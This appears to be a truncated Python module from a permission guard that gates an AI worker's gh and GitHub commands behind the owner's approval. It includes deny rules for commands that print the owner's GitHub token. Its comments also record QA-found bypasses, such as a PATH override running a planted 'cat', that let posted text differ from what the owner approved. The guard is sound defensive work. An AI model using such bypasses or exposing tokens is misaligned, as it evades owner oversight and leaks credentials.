# head it can't tell is; and whether the line (or an earlier one: Events) sends gh to another
# host than github.com.
OWN_PRS: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "OWN_PRS", default=frozenset()
)
UNVERIFIED_PRS: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "UNVERIFIED_PRS", default=frozenset()
)
HOST_ELSEWHERE: contextvars.ContextVar[bool] = contextvars.ContextVar(
    "HOST_ELSEWHERE", default=False
)
# Why the gh command read doesn't stand as a command of its own, as a comment's card needs (""
# when it does: gh_standing), asked of gh_refusal's line; another program's gh (`find -exec`,
# xargs, a shell's `-c`) never does.
GH_STANDING: contextvars.ContextVar[Callable[[], str]] = contextvars.ContextVar(
    "GH_STANDING", default=lambda: ""
)
# An approval (`gh pr review --approve`, `-a`; GitHub's API for one): a person's own, so the
# owner's OK first, whatever the worker opened (approves).
GH_REVIEW = re.compile(r"\b(?i:gh)\s+pr\s+review\b")  # (gh's name in any case: GH_SAID.)
API_REVIEWS = re.compile(r"pulls/\d+/reviews|addPullRequestReview|submitPullRequestReview")
API_APPROVE = re.compile(r"\bAPPROVE\b")
LINE_PARTS = re.compile(r"[;&|\n]")
APPROVING = "approving a PR as the owner"
# A comment as the owner (Dec 15: "approve pr/reply comment需要user 同意"): what they would say on
# GitHub, by any route (gh, its API, GraphQL, its MCP server): a comment, a reply, a review that
# comments or asks for changes, new words in one of theirs. Its card shows the part of the line
# that says it and marks its words, written out in the command (RC6-1). Reading comments,
# reactions, a PR's or an issue's own text and a pending review no one sees yet run.
COMMENTING = "posting a comment, reply or review on GitHub as the owner"
# 0.1.81 (the owner's call): a comment deleted as the owner's account, theirs or anyone's (an
# issue's or a PR's, a review's, a commit's; by gh api, GraphQL, or gh's `--delete-last`: the
# account's last), waits for their OK, theirs alone to allow (their voice: CARD_KINDS), unless the
# worker's own task posted that very comment (OWN_COMMENTS).
COMMENT_DELETED = "deleting a comment your tasks didn't post"
# The comments the worker's tasks posted, as the gh that posted them printed them
# (TaskActions.worker_comments: "owner/repo#issuecomment-N", "#discussion_rN", "#commitcomment-N";
# "node:<id>", their node's, which GraphQL deletes by).
OWN_COMMENTS: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "OWN_COMMENTS", default=frozenset()
)
# A REST path that deletes one (comment_deleted_own), by what it is: an issue's or a PR's
# conversation comment, a PR review's, a commit's.
API_COMMENT = re.compile(r"repos/[^/]+/[^/]+/(?:(issues|pulls)/)?comments/(\d+)")
COMMENT_ANCHORS = {"issues": "issuecomment-", "pulls": "discussion_r", None: "commitcomment-"}


def comment_deleted_own(repo: str, path: str) -> bool:
    """Whether the comment a DELETE of `path` deletes is one the worker's own task posted."""
    found = API_COMMENT.fullmatch(path.strip("/"))
    if not repo or not found:
        return False
    return f"{repo}#{COMMENT_ANCHORS[found[1]]}{found[2]}" in OWN_COMMENTS.get()


# The words of a comment, review or approval that waits for the owner are what its card marks
# (0.1.73 RC6-1, the rest of RC5-2: a heredoc on another descriptor, zsh joining a pipe and a
# heredoc, a function swapping them, each posted words the card didn't show). So they may be only
# text written out in a gh command of its own: `--body`, `-b`, `-f body=`, `-F body=`, a close's
# `--comment`, with no `$`, backquote, substitution, pattern or `~`; or `--body "$(cat <<'EOF'` …
# `EOF` `)"`, its marker quoted (Said). Anything else is refused at once, with no card, the worker
# told how to write it: one more step for it, none for the owner.
WORDS_UNSAID = (
    "a comment, reply, review or approval as the owner whose words aren't written out in a gh "
    "command of its own (read from a file, standard input or an editor, made of a variable, or "
    "given gh through a pipe, a redirection, another descriptor, a function, an alias or another "
    "program), which the owner's card can't show as they'll be posted"
)
WORDS_EXPANDED = (
    "a comment, reply, review or approval as the owner whose words hold `$`, a backquote, a "
    "substitution, a pattern or `~`, which the shell may change as it runs: the owner's card "
    "can't show them as they'll be posted"
)
WORDS_UNPAIRED = (
    "a comment, reply, review or approval as the owner whose words in `$(cat <<'EOF' … EOF)` "
    "shells read differently (a quote, a parenthesis or a backquote without its pair, a `#` "
    "that hides one, `$(`, `${`, `$'` or `$\"` in them, a line ending in a backslash, or more in "
    "it than `cat` and the heredoc)"
)
FLOOR_WORDS_IN = (
    "Write the words out in a gh command of its own, with no pipe, redirection, function or "
    "alias around it: `--body 'Looks good'` (`-f body='…'` with gh api), or for words with `$` or "
    "a backquote `--body \"$(cat <<'EOF'` … one line `EOF`, then `)\"` (the marker quoted). Then "
    "run it again: it waits for the owner's OK on a card that marks exactly those words."
)
FLOOR_WORDS_EXPANDED = (
    "Write such words as `--body \"$(cat <<'EOF'` … one line `EOF`, then `)\"` (the marker "
    "quoted, so the shell expands nothing in them; `-f body=\"$(cat <<'EOF'` … with gh api); "
    "words with none of those can go in `--body '…'`. Then run it again: it waits for the owner's "
    "OK on a card that marks exactly those words."
)
FLOOR_WORDS_PAIRED = (
    "Pair each quote, parenthesis and backquote in the words (or leave them out), write no `$(`, "
    "`${`, `$'` or `$\"` in them and end no line with a backslash, and put nothing in `$( … )` but "
    "`cat <<'EOF'`, the words and `EOF`; words with neither `$` nor a backquote can go in "
    '`--body "…"` instead. Then run it again: it waits for the owner\'s OK on a card that marks '
    "exactly those words."
)
# (0.1.75, QA's RC1-3 of 0.1.74: `PATH=$PWD/bin:$PATH; gh pr comment 7 --body "$(cat <<'EOF'` …
# ran ./bin/cat, and gh posted what it printed; a PATH on gh's own command runs another gh.)
WORDS_ALONE = (
    "a comment, reply, review or approval as the owner in a line with other commands than a `cd …"
    " &&` before it (any of them may change which gh, or which cat of its words, runs: PATH set, "
    "`hash`, a function, a script), or with PATH set on its own gh: the owner's card can't show "
    "what will be posted"
)
FLOOR_WORDS_ALONE = (
    "Run the gh command in a line of its own, with nothing before it but a `cd … &&` and nothing "
    "after it: `gh pr comment 7 --body 'Looks good'` (for words with `$` or a backquote, `--body "
    "\"$(cat <<'EOF'` … one line `EOF`, then `)\"`). Then it waits for the owner's OK on a card "
    "that marks exactly those words."
)
WORDS_SAID = {
    WORDS_UNSAID: FLOOR_WORDS_IN,
    WORDS_EXPANDED: FLOOR_WORDS_EXPANDED,
    WORDS_UNPAIRED: FLOOR_WORDS_PAIRED,
    WORDS_ALONE: FLOOR_WORDS_ALONE,
}
# Made as a command runs: a variable's or an expansion's `$`, a substitution (MADE_UP), `${…}`
# and `$'…'` (marked); a backquote left in a word is text (its substitutions are MADE_UP).
RUNTIME_MADE = re.compile("[$\x00\x02]")


class Said(str):
    """A comment's words written out in the line as `"$(cat <<'EOF'` … `EOF` `)"`, its marker
    quoted, as every shell reads them (said_word): read as those words, what the card marks
    (RC6-1); `$` and backquotes in them are text."""


class Unpaired(str):
    """A word that is `"$(cat <<…` but not as every shell reads it the same (said_word): a quote,
    a parenthesis or a backquote without its pair, a line a backslash ends, more in it."""


# 0.1.77 (the friction review, R8): a comment's, review's or approval's words from a file the line
# names plainly (`--body-file note.md`, `-F note.md`, `"$(cat note.md)"`, gh api's `-F
# body=@note.md`) are shown on its card as read (body_file): a regular file, not a link, of at
# most MOST_BODY_FILE bytes of UTF-8 text, named with no expansion; a relative name from the
# line's folder (none past a `cd`: line_folder). The owner's OK holds for those very words
# (approvals: said_now); the file changed, the line asks again.
MOST_BODY_FILE = 65_536
PLAIN_FILE = re.compile(r"[\w.@%+,:/-]+")
CAT_FILE = re.compile(r"cat[ \t]+([\w.@%+,:/-]+)[ \t]*")


class FileSaid(str):
    """A comment's words written as `"$(cat note.md)"` (said_word): to every reader of the floor
    a word made as it runs (MADE_UP); to a comment's, the file's text (body_file), which its
    card shows."""

    path: str = ""


def file_said(prefix: str, path: str) -> FileSaid:
    found = FileSaid(prefix + MADE_UP)
    found.path = path
    return found


def body_file(name: str) -> str | None:
    """The text a comment's words come from, of a file the line names (`--body-file`, FileSaid,
    `-F body=@`), as its card shows it; None when it can't be shown so (MOST_BODY_FILE)."""
    from .settings_guard import read_regular  # (settings_guard imports this module.)

    if name in {"", "-"} or not PLAIN_FILE.fullmatch(name):
        return None
    path = Path(name)
    if not path.is_absolute():
        if not (here := GH_HERE.get()):
            return None
        path = Path(here) / path
    try:
        return read_regular(path, MOST_BODY_FILE).decode("utf-8")
    except (OSError, UnicodeDecodeError):
        return None


def said_value(value: str) -> str:
    """A comment's words as posted (posted_words): a file's text for `"$(cat note.md)"` (the
    shell drops its last line ends), else as written."""
    if isinstance(value, FileSaid):
        return (body_file(value.path) or "").rstrip("\n")
    return value


# `$(cat <<'EOF'` … `EOF` `)`'s text: `cat`, a heredoc whose marker is quoted (nothing in it
# expanded), its words, the marker's own line, and nothing after it but blanks; a marker not
# quoted (CAT_UNQUOTED) expands what the words hold.
CAT_HEREDOC = re.compile(
    r"cat[ \t]*<<[ \t]*(?:'([A-Za-z_][A-Za-z0-9_]*)'|\"([A-Za-z_][A-Za-z0-9_]*)\")[ \t]*\n"
)
CAT_START = re.compile(r"cat\b[^\n]*<<")
NESTED_EXPANSION = re.compile(r"\$[({\[]")
CAT_UNQUOTED = re.compile(r"cat[ \t]*<<[ \t]*[A-Za-z_]")


def said_word(prefix: str, text: str | None) -> str:
    """A word `prefix` + a substitution whose text, as the line writes it, is `text`: Said when it
    is `cat <<'EOF'`, its words and `EOF` as every shell reads it (cat_heredoc); Unpaired when
    it is another `cat <<…`; else the word as it was (words made as it runs, a marker unquoted
    too)."""
    if text is not None and (found := CAT_FILE.fullmatch(text)):
        return file_said(prefix, found[1])  # (R8: `"$(cat note.md)"`, its card showing them.)
    if text is None or not CAT_START.match(text) or CAT_UNQUOTED.match(text):
        return prefix + MADE_UP
    words = cat_heredoc(text)
    return Unpaired(prefix + MADE_UP) if words is None else Said(prefix + words)


def cat_heredoc(text: str) -> str | None:
    """The words `$(cat <<'EOF'` … `EOF` `)` gives, from the substitution's text as written: its
    heredoc's lines up to the marker's own line, without the line ends a substitution drops; None
    when there is more in it, or when macOS's bash 3.2 would read it otherwise than bash 4+ and
    zsh do (it ends a substitution as it pairs quotes and parentheses, reading no heredoc, as it
    reads the line and again, comments read, as it expands the word; and joins a line a
    backslash ends: bash32_end)."""
    found = CAT_HEREDOC.match(text)
    if found is None or "\\\n" in text or "\x01" in text or "\x7f" in text:
        return None
    if "$'" in text or '$"' in text or NESTED_EXPANSION.search(text):
        return None  # (bash 3.2 rewrites `$'…'`, `$"…"`; reads `$(`, `${` past quotes there.)
    marker, at = found[1] or found[2], found.end()
    lines = text[at:].split("\n")
    if marker not in lines:
        return None
    ends = lines.index(marker)
    if "".join(lines[ends + 1 :]).strip(" \t"):
        return None  # (More after the marker's line: commands too.)
    if {bash32_end(text + ")", 0, comments=reading) for reading in (False, True)} != {
        len(text) + 1
    }:
        return None
    return "\n".join(lines[:ends]).rstrip("\n")


# What macOS's bash 3.2 reads a substitution's text by, inside `$( … )`, double quotes and
# backquotes (bash32_end): the rest of it passed over at once.
BASH32_STOPS = {
    "(": re.compile(r"[\\'\"`()#]"),
    '"': re.compile(r'[\\"`$]'),
    "`": re.compile(r"[\\`$]"),
}


def bash32_end(text: str, at: int, opening: str = "(", comments: bool = False) -> int:
    """Where macOS's bash 3.2 ends a construct that opens just before `at`, past its end: `$(`
    with its parentheses counted, a quote or a backquote it pairs, a backslash's character
    passed over; -1 where it doesn't, or where a substitution nests in quotes in it (not read
    here: fails closed). It reads `$( … )` twice: as it reads the line, with no comment
    (parse_matched_pair), and as it expands the word, `#` first or after a blank to the line's
    end a comment (`comments`: extract_delimited_string)."""
    if opening == "'":
        end = text.find("'", at)
        return -1 if end < 0 else end + 1
    stops, count, start = BASH32_STOPS[opening], 1, at
    while stop := stops.search(text, at):
        char, at = stop.group(), stop.end()
        if char == "\\":
            at += 1
        elif char == "#":
            commented = comments and (at - 1 == start or text[at - 2] in "\n \t")
            if commented and (at := text.find("\n", at) + 1) == 0:
                return -1
        elif char == "$":
            if text[at : at + 1] in {"(", "{", "["}:
                return -1
        elif opening == "(" and char == "(":
            count += 1
        elif opening == "(" and char == ")":
            count -= 1
            if count == 0:
                return at
        elif char == opening:
            return at
        elif (at := bash32_end(text, at, char)) < 0:
            return -1
    return -1


# What the worker is told with it: this one stays on its one card (drafted again it would ask
# twice, or, allowed, be posted twice), and the way its next reply or review follows the owner's
# Pull requests settings (Chief of Staff posts it, never a worker's gh: prwork.publication).
FLOOR_REPLY = (
    "This one waits on its card: don't post or draft it another way. Draft your next reply or "
    "review on a PR with draft_github_review instead: Chief of Staff posts it as the owner's "
    "Pull requests settings say (at once on their PRs where they chose Automatic)."
)
# Only a line that names git or gh is read further: the rest costs one search.
FLOOR_WORDS = re.compile(r"\b(git|gh)\b")


def floor_named(text: str) -> bool:
    """Whether a text names git or gh as a word (FLOOR_WORDS), read only where it holds one."""
    return ("gh" in text or "git" in text) and FLOOR_WORDS.search(text) is not None


GH_WORD = re.compile(r"\bgh\b")
GITHUB_NAMED = re.compile(r"github", re.IGNORECASE)


SLACK_NAMED = re.compile(r"slack", re.IGNORECASE)
SLACK_POST = "Denied: posting to Slack as the owner"
# A worker's Slack write refused: nothing goes to Slack as the owner but through a card they send
# (0.1.65: what it tried to send waits on one, Events.floor).
SLACK_ROUTE = (
    "A reply goes through draft_slack_reply (draft_reply without Slack access): it waits on its "
    "card for the owner's OK, and their Send posts it."
)


def slack_server(name: str, config: Any) -> bool:
    """Whether an MCP server is Slack's: by its name, its command and arguments, or its URL."""
    if SLACK_NAMED.search(name):
        return True
    if not isinstance(config, dict):
        return False
    parts = [config.get("command"), config.get("url"), *(config.get("args") or [])]
    return any(isinstance(part, str) and SLACK_NAMED.search(part) for part in parts)


def github_server(name: str, config: Any) -> bool:
    """Whether an MCP server is GitHub's: by its name, its command and arguments, or its URL."""
    if GITHUB_NAMED.search(name):
        return True
    if not isinstance(config, dict):
        return False
    parts = [config.get("command"), config.get("url"), *(config.get("args") or [])]
    return any(isinstance(part, str) and GITHUB_NAMED.search(part) for part in parts)


# gh's commands by what they do as the owner (0.1.73). Those that only read (or work on this
# machine only: a clone, a checkout, a download), by command group (GH_READS; None: any of the
# group's), and ordinary work (GH_FREE) run at once; some are read by their words first (a PR's
# review and merge, a repository's creation, edit and sync, a release: gh_free_words). Any other
# waits for the owner's OK (GH_SAYS: what it does, in plain words), a new command of gh's too, an
# extension's and an alias's. `gh api` is read by its endpoint (gh_api_refusal). `gh auth token`
# and `gh auth status --show-token` never run (the token given to gh's own commands does:
# token_for_gh).
GH_READS: dict[str, frozenset[str] | None] = {
    "search": None, "browse": None, "help": None, "completion": None, "status": frozenset(),
    "version": frozenset(),
    "pr": frozenset({"view", "list", "status", "checks", "diff", "checkout"}),
    "issue": frozenset({"view", "list", "status"}),
    "run": frozenset({"view", "list", "watch", "download"}),
    "workflow": frozenset({"view", "list"}),
    "repo": frozenset({"view", "list", "clone", "set-default"}),
    "release": frozenset({"view", "list", "download", "verify", "verify-asset"}),
    "secret": frozenset({"list"}), "variable": frozenset({"list", "get"}),
    "label": frozenset({"list"}), "ruleset": frozenset({"list", "view", "check"}),
    "gist": frozenset({"view", "list", "clone"}), "cache": frozenset({"list"}),
    "auth": frozenset({"status"}), "config": frozenset({"get", "list"}),
    "alias": frozenset({"list"}), "extension": frozenset({"list", "search", "browse"}),
    "codespace": frozenset({"list", "view"}), "org": frozenset({"list"}),
    "project": frozenset({"view", "list", "item-list", "field-list"}),
    "attestation": frozenset({"verify", "download", "trusted-root"}),
    "agent-task": frozenset({"list", "view"}), "gpg-key": frozenset({"list"}),
    "ssh-key": frozenset({"list"}),
}  # fmt: skip
GH_FREE: dict[str, frozenset[str]] = {
    "pr": frozenset({"create", "new", "edit", "comment", "review", "ready", "close", "reopen",
                     "lock", "unlock", "update-branch", "revert", "merge"}),
    "issue": frozenset({"create", "new", "edit", "comment", "close", "reopen", "lock", "unlock",
                        "pin", "unpin", "develop"}),
    "label": frozenset({"create", "edit", "clone"}),
    "repo": frozenset({"create", "new", "fork", "edit", "sync"}),
    # CI, all of it (the owner, Dec 16): runs, workflows and caches.
    "workflow": frozenset({"run", "enable", "disable"}),
    "run": frozenset({"rerun", "cancel", "delete"}),
    "cache": frozenset({"delete"}),
    "release": frozenset({"create", "new", "edit", "upload"}),
}  # fmt: skip
# Actions variables, by gh or GitHub's API alike (0.1.80 RC2, QA's M-1: one rule): a repository's
# own, which Autopilot may allow; an organization's (which may reach all its repositories), an
# environment's (what deploys) and one shown to other repositories, which are the owner's
# (CARD_KINDS). `gh variable`'s flags that name one of those, as gh 2.89 has them (gh_flags).
REPO_VARIABLES = "changing a repository's Actions variables"
SHARED_VARIABLES = (
    "changing Actions variables of an organization or an environment, or shown to other "
    "repositories"
)
VARIABLE_FLAGS = {
    "--body": ("b", True), "--env": ("e", True), "--env-file": ("f", True), "--org": ("o", True),
    "--repos": ("r", True), "--visibility": ("v", True), "--repo": ("R", True),
    "--help": ("h", False),
}  # fmt: skip
VARIABLE_SHARED = ("--env", "--org", "--repos", "--visibility")


def variable_said(words: list[str]) -> str:
    """What `gh variable set|delete` changes, by its flags (gh_flags): a repository's own
    variables, or those of an organization or an environment, or shown to other repositories
    (where gh's words aren't read for certain: the owner's)."""
    flags = gh_flags(words, VARIABLE_FLAGS)
    if not flags.certain or any(flags.values.get(name) for name in VARIABLE_SHARED):
        return SHARED_VARIABLES
    return REPO_VARIABLES


# What a command that waits for the owner's OK does, by group and command (None: any of the
# group's but its reads).
GH_SAYS: dict[tuple[str, str | None], str] = {
    ("issue", "delete"): "deleting an issue",
    ("issue", "transfer"): "moving an issue to another repository",
    ("repo", "delete"): "deleting a repository",
    ("repo", "archive"): "archiving a repository",
    ("repo", "unarchive"): "unarchiving a repository",
    ("repo", "rename"): "renaming a repository",
    ("repo", "deploy-key"): "changing a repository's deploy keys",
    ("repo", "autolink"): "changing a repository's autolinks",
    ("release", "delete"): "deleting a release",
    ("release", "delete-asset"): "deleting a release's file",
    ("label", "delete"): "deleting a label",
    ("secret", None): "changing a repository's or an organization's secrets",
    ("variable", None): REPO_VARIABLES,
    ("gist", None): "writing a gist (public, or seen by anyone with its link)",
    ("auth", None): "changing how gh is signed in",
    ("config", None): "changing gh's settings",
    ("alias", None): "changing gh's aliases",
    ("extension", None): "installing, changing or running a gh extension",
    ("codespace", None): "changing a codespace",
    ("project", None): "changing a project",
    ("ssh-key", None): "changing the account's SSH keys",
    ("gpg-key", None): "changing the account's GPG keys",
    ("agent-task", None): "starting a Copilot agent task",
    ("copilot", None): "running Copilot through gh",
    ("preview", None): "running a preview command of gh's",
}
PUBLIC_REPO = "creating a public repository"
INTERNAL_REPO = "creating an internal repository (seen across its organization)"
UNSAID_REPO = "creating a repository whose visibility the command doesn't say (add --private)"
VISIBILITY = "changing a repository's visibility"
ARCHIVING = "archiving a repository"
UNARCHIVING = "unarchiving a repository"
RENAMING = "renaming a repository"
DEFAULT_BRANCH = "changing the default branch of a repository your tasks didn't create"
REPO_SETTINGS = "changing a repository's settings ({flags})"
SYNCED = "updating a repository's branch on GitHub from another (`gh repo sync`)"
# A repository archived or renamed through gh api (its fields: api_kind_refusal), and a label or a
# milestone deleted (API_SAYS, GitHub's MCP server), as gh's own say it (GH_SAYS).
REPO_ARCHIVED = "archiving a repository"
REPO_RENAMED = "renaming a repository"
LABEL_DELETED = "deleting a label"
MILESTONE_DELETED = "deleting a milestone"
PUBLIC_RELEASE = "a release in a public repository"
# (0.1.77, R10: GitHub is asked as the floor reads a release, Events.wanted_facts; this is when it
# can't say: it doesn't answer, another host.)
MAYBE_PUBLIC_RELEASE = (
    "a release in a repository whose visibility GitHub didn't say (it may be public)"
)
# (0.1.78, QA's G-4 on 0.1.77 RC3: and when the repository can't be told, GitHub not asked of it: a
# `cd` before gh the floor doesn't follow, a line that re-points gh, a folder another command
# gives gh.)
UNTOLD_RELEASE = (
    "a release where Chief of Staff can't tell which repository the line releases in (it may be "
    "public)"
)
# `gh repo edit`'s options that run at once (their values are text), and those that take a value.
REPO_EDIT_FREE = frozenset({
    "-d", "--description", "-h", "--homepage", "--add-topic", "--remove-topic",
    "--enable-issues", "--enable-wiki", "--enable-projects", "--enable-discussions",
    "--enable-merge-commit", "--enable-squash-merge", "--enable-rebase-merge",
    "--enable-auto-merge", "--delete-branch-on-merge", "--allow-update-branch", "--template",
    "--squash-merge-commit-message", "--help",
})  # fmt: skip
REPO_EDIT_VALUED = frozenset({"-d", "--description", "-h", "--homepage", "--add-topic",
                              "--remove-topic", "--default-branch", "--visibility",
                              "--squash-merge-commit-message"})  # fmt: skip
FALSE_WORDS = frozenset({"false", "0", "f", "no", "off"})
GH_NESTED_READS = {
    ("repo", "deploy-key"): frozenset({"list"}),
    ("repo", "autolink"): frozenset({"list", "view"}),
    ("repo", "gitignore"): frozenset({"list", "view"}),
    ("repo", "license"): frozenset({"list", "view"}),
}
# gh's own command groups: a word `gh` followed by one, wherever it stands in a command (`uv run
# gh …`, `find … -exec gh …`), runs gh; one of the programs that only print or search text
# (`echo`, `grep`) does not.
GH_GROUPS = frozenset({*GH_READS, "api", "copilot", "preview", "accessibility"})
GH_TEXT = frozenset({
    "echo", "printf", "grep", "egrep", "fgrep", "rg", "ag", "ack", "cat", "head", "tail", "less",
    "more", "wc", "sort", "uniq", "cut", "diff", "ls", "stat", "which", "whereis", "type", "man",
    "tldr", "basename", "dirname", "realpath", "readlink", "brew", "apt", "apt-get", "jq", "yq",
    "git",
})  # fmt: skip
# gh's options that take no value: before its command they take none from the words after
# them (any other does, as cobra reads them).
GH_FLAGS = frozenset({"-h", "--help", "--version"})
GH_HELP = frozenset({"-h", "--help"})
GH_KEY_ELSEWHERE = (
    "the owner's token (`gh auth token`) printed or given to more than gh's own commands (as "
    "another of the owner's accounts, put GH_TOKEN=$(gh auth token --user <login>) right before "
    "each gh command; git gets it only in a repository the same line clones)"
)
GH_SHOWS_KEYS = (
    "a command that prints the owner's tokens (`gh auth status --show-token`, `gh config get "
    "oauth_token`)"
)
# gh's settings that hold a token (`oauth_token`, kept in hosts.yml when not in the keychain).
GH_TOKEN_SETTING = re.compile(r"token", re.IGNORECASE)
GH_UNCHECKED = (
    "a line that runs gh in a way that can't be checked (run gh's command directly, any "
    "variable in it quoted)"
)
# `gh api`'s options that take a value (the rest take none).
GH_API_VALUED = frozenset({"-X", "--method", "-f", "--raw-field", "-F", "--field", "--input",
                           "-H", "--header", "-q", "--jq", "-t", "--template", "--hostname",
                           "-p", "--preview", "--cache"})  # fmt: skip
GH_API_FIELDS = frozenset({"-f", "--raw-field", "-F", "--field"})
GH_API_SWITCHES = "i"  # (`-i`, --include: its one switch of a letter.)
# A GraphQL query read plainly: it starts as one (a mutation in it would be another operation,
# which runs only as operationName names it); none of the shell's substitutions in it.
GH_QUERY_START = re.compile(r"\s*(?:query\b|\{)")
GH_QUERY_SUBSTITUTED = re.compile(r"\$[({]|[`\x00]")
# git's options whose value is text, not a command (a message; what log searches for): not
# read for gh, nor are `git grep`'s words. The rest are (what `-c`, `rebase -x`, `submodule
# foreach` or `bisect run` give git to run).
GIT_TEXT_LONG = frozenset(
    {"--message", "--grep", "--author", "--committer", "--format", "--pretty"}
)
GIT_TEXT_SHORT = "mSG"
# gh as code names it: past quotes, brackets and commas (GH_CODE_MARKS), up to where its
# command ends.
GH_CODE_MARKS = re.compile(r"[\"'\[\],{}]")
GH_IN_CODE = re.compile(r"(?<![\w.-])gh(?:\.exe)?\s+([^;&|()<>\n`]*)", re.IGNORECASE)
GH_NAMED = re.compile(r"\bgh\b", re.IGNORECASE)
GH_PLAIN_WORD = re.compile(r"[a-z][a-z0-9-]*")
GH_API_READS = frozenset({"GET", "HEAD"})


def gh_path(words: list[str]) -> tuple[list[str], list[str]]:
    """gh's command (its group, its command, and a nested group's command: GH_NESTED_READS), as
    cobra finds it past options (one met before the command is whole takes the word after it,
    unless it is one of GH_FLAGS or has `=`); and the words after it."""
    path: list[str] = []
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            break
        if word.startswith("-") and len(word) > 1:
            if "=" not in word and word not in GH_FLAGS:
                at += 1  # (`gh -R o/r pr view`, `gh pr -R o/r view`.)
            continue
        path.append(word)
        if path == ["api"] or len(path) == 3:  # (`gh api`'s endpoint: a word it is given.)
            break
        if len(path) == 2 and tuple(path) not in GH_NESTED_READS:
            break
    return path, words[at:]


# The variables of the floor's line whose value, given unquoted, is one word whatever it is, and
# "\x00" where each substitution's is (one_words).
ONE_WORDS: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "ONE_WORDS", default=frozenset()
)
# What a jq filter that gives one field of GitHub's answer names: a number, or an id.
ID_FIELD = re.compile(r"\.(?:[\w.\[\]?-]*\.)?(?:databaseId|number|id|run_id)")
ONE_WORD_UNKNOWN = re.compile(r"ifs|gh_host|gh_enterprise")
ID_FIRST = re.compile(r"(?:head|tail)(?: -(?:n ?)?\d+)?")
JQ_PATH = re.compile(r"\.[\w.\[\]?-]*")
JQ_SELECT = re.compile(r"\bselect\((?:[^()]|\([^()]*\))*\)")
# The options whose answer stays that (each as a word of its own: gh takes the last `-q`).
ID_OPTION = re.compile(
    r"-(?:[qRbwseuc]|L\d*)|--(?:jq|json|repo|limit|branch|workflow|status|event|commit|state|paginate"
    r"|head|base|author|label)"
)
# An endpoint whose answer is GitHub's own, no file's text of a repository's.
ID_ENDPOINT = re.compile(
    r"/?repos/[\w.-]+/[\w.-]+/(?:actions|check-runs|check-suites|commits|pulls|issues)[\w./?=&-]*"
)
MOST_ANSWERS = 32
VALUE_READ = re.compile(r"\$(?:\{(\w+)\}|(\w+))")
GH_API_SAID = re.compile(r"\bapi\b")


def one_word(word: str) -> bool:
    """Whether a word of variables and substitutions, unquoted, is given as one word, and no
    option: it starts with a plain character, and each of them is one of ONE_WORDS."""
    known = ONE_WORDS.get()
    left = VALUE_READ.sub(lambda found: "" if (found[1] or found[2]) in known else "$", word)
    left = left.replace("\x00", "") if "\x00" in known else left
    return re.match(r"[\w/]", word) is not None and not UNSETTLED.search(left)


def one_words(command: str) -> frozenset[str]:
    """ONE_WORDS of a line: a variable it sets (each of its mentions a setting read here, a use, or
    where none can be one: placed) to a plain word, or to what an id_answer prints (`id=$(gh run
    list … -q '.[0].databaseId')`, `for j in $(gh api … -q '.jobs[].id')`: any other's list may
    hold a pattern, which a shell expands to a file's name with a space in it). None where it
    gives a shell a script, or names IFS or another host of gh's."""
    if (
        "$" not in command
        or len(command) > MOST_LINE  # (Refused for that: floor_unread.)
        or not GH_API_SAID.search(command)
        or ONE_WORD_UNKNOWN.search(squashed(command))
    ):
        return frozenset()
    runs = line_runs(command)
    if runs is None or any(run.script for run in runs):
        return frozenset()
    mentions = mentions_left(command)
    if mentions is None:
        return frozenset()
    bodies = list(dict.fromkeys((shell_commands(command, whole=True) or ((), ()))[1]))
    if len(bodies) > MOST_ANSWERS:
        return frozenset()
    values = {name: value for run in runs if not run.rest
              for name, value in assigned(run.words).items()
              if PLAIN_VALUE.fullmatch(value) and mentions.get(name) == 1}  # fmt: skip
    ids = [body for body in bodies if id_answer(body, values)]
    single = lambda word: not re.search(r"[$`*?\[\s\x00]", word)  # noqa: E731
    found: collections.Counter[str] = collections.Counter()
    for run in runs:
        if run.words[:1] == ["for"] and run.words[2:3] == ["in"]:
            found[run.words[1]] += all(map(single, run.words[3:]))
        for word in run.words if not run.rest else []:
            name, equals, value = word.partition("=")
            found[name] += bool(equals and value) and single(value)
    for body in ids:  # (The whole of the value, or of the list: nothing beside it.)
        text = re.escape(body)
        value = rf"(?<!\w)(\w+)=(\x22?)\$\({text}\)\2(?=[\s;&|)]|$)"
        listed = rf"(?<!\w)for (\w+) in \$\({text}\)(?=\s*[;\n])"
        found.update(each[1] for each in re.finditer(value, command))
        found.update(each[1] for each in re.finditer(listed, command))
    names = {name for name, times in found.items() if times and mentions.get(name) == times}
    return frozenset(names | ({"\x00"} if bodies and len(ids) == len(bodies) else set()))


def id_answer(body: str, values: dict[str, str]) -> bool:
    """Whether a substitution's command prints only ids of GitHub's (numbers, or an id: no space
    in any): a gh command that reads, given a jq filter that gives one such field, its `head`; the
    variables in it those whose plain value is one of `values`."""
    parsed = shell_commands(body, whole=True)
    if parsed is None or parsed[1] or not parsed[0]:
        return False
    (_, words), *after = parsed[0]
    given = settled([word for word in words if word != "2>/dev/null"], values)
    first = all(joiner == "|" and ID_FIRST.fullmatch(" ".join(said)) for joiner, said in after)
    if not first or any(isinstance(word, Redirecting) for word in given):
        return False
    if given[:2] == ["gh", "api"]:
        if not given[2:] or not ID_ENDPOINT.fullmatch(given[2]):
            return False
        options = given[3:]
    elif given[:1] == ["gh"] and given[1:2] and given[1] in {"run", "pr", "issue"}:
        if given[2:3] not in (["list"], ["view"]) or "--json" not in given:
            return False
        options = given[3:]
    else:
        return False
    filters = [word for option, word in itertools.pairwise(options) if option in {"-q", "--jq"}]
    known = all(
        not UNSETTLED.search(word) and (word[:1] != "-" or ID_OPTION.fullmatch(word))
        for word in options
    )
    if not known or len(filters) != 1 or len(filters[0]) > MOST_VALUE or ".." in filters[0]:
        return False
    *steps, last = [step.strip() for step in JQ_SELECT.sub(".", filters[0]).split("|")]
    return all(map(JQ_PATH.fullmatch, steps)) and ID_FIELD.fullmatch(last) is not None


def gh_command(words: list[str], own: frozenset[str]) -> str | None:
    """Why a worker may not run gh with these words (what follows `gh`) as it is, None when it
    may: a Gated reason waits for the owner's OK."""
    path, rest = gh_path(words)
    before = words[: len(words) - len(rest)]
    if any(UNSETTLED.search(word) for word in path) or any(
        isinstance(word, Splitting) for word in before
    ):
        return GH_UNCHECKED  # (Its command in a variable or a substitution, or maybe so.)
    if not path:
        return None  # gh's help, its version.
    group = path[0]
    apart = [word for word in rest if isinstance(word, Splitting) and not one_word(word)]
